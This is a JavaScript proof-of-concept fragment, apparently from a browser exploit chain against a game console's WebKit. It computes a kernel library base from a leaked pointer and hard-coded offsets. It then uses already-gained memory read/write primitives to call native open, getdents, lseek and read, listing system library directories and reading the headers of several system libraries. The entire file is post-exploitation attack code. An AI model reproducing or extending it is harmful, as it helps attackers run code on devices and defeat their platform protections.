// List common_ex/lib and common_ex/font2; check for a plain-ELF WebKit lib.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const d0 = malloc(0x1000), d1 = malloc(0x1000), d2 = malloc(0x1000), d3 = malloc(0x1000);
  const h0 = malloc(0x10), h1 = malloc(0x10), h2 = malloc(0x10);
  const open = S(0x1bed0), getdents = S(0x1d550), lseek = S(0x1cf50), read = S(0x1b8d0);

  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 10; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };
  globalThis.PROBE_OUTPUTS = [
    ...windows('lib0', d0), ...windows('lib1', d1),
    ...windows('f20', d2), ...windows('f21', d3),
    { tag: 'h_nk', addr: h0, length: 16 },
    { tag: 'h_cit', addr: h1, length: 16 },
    { tag: 'h_agc', addr: h2, length: 16 },
  ];

  return [
    { address: open, args: [str('/RY4BD8rpuW/common_ex/lib'), 0, 0], tag: 'o_lib' },
    { address: getdents, args: [5, d0, 0x1000], tag: 'gd_lib0' },
    { address: getdents, args: [5, d1, 0x1000], tag: 'gd_lib1' },
    { address: open, args: [str('/RY4BD8rpuW/common_ex/font2'), 0, 0], tag: 'o_f2' },
    { address: getdents, args: [8, d2, 0x1000], tag: 'gd_f20' },
    { address: getdents, args: [8, d3, 0x1000], tag: 'gd_f21' },
    { address: open, args: [str('/RY4BD8rpuW/common_ex/lib/libSceNKWebKit.sprx'), 0, 0], tag: 'o_nk' },
    { address: lseek, args: [9, 0, 2], tag: 'nk_size' },
    { address: lseek, args: [9, 0, 0], tag: 'nk_seek' },
    { address: read, args: [9, h0, 4], tag: 'nk_hdr' },
    { address: open, args: [str('/RY4BD8rpuW/common_ex/lib/citroncore.elf'), 0, 0], tag: 'o_cit' },
    { address: lseek, args: [10, 0, 2], tag: 'cit_size' },
    { address: lseek, args: [10, 0, 0], tag: 'cit_seek' },
    { address: read, args: [10, h1, 4], tag: 'cit_hdr' },
    { address: open, args: [str('/RY4BD8rpuW/common_ex/lib/libSceAgc.sprx'), 0, 0], tag: 'o_agc' },
    { address: lseek, args: [11, 0, 2], tag: 'agc_size' },
    { address: lseek, args: [11, 0, 0], tag: 'agc_seek' },
    { address: read, args: [11, h2, 4], tag: 'agc_hdr' },
  ];
}
